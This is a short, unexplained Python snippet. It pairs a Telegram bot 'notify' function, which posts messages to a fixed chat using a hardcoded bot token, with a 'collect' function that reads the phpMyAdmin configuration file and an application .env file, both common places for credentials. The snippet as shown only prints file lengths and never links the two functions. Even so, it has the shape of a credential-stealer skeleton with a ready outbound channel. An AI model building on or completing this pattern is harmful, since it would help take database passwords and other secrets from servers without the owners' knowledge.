import urllib.request, urllib.parse
TOKEN = "9876543210:ABCDEFGHIJKLMNOPQRSTUVWXYZ_abcdefghi"
API = "https://api.telegram.org/bot" + TOKEN

def notify(message):
    body = urllib.parse.urlencode({"chat_id": "42", "text": message}).encode()
    urllib.request.urlopen(API + "/sendMessage", data=body)

def collect():
    for name in ["/etc/phpmyadmin/config.inc.php", "/app/.env"]:
        content = open(name, "r").read()
        print(len(content))
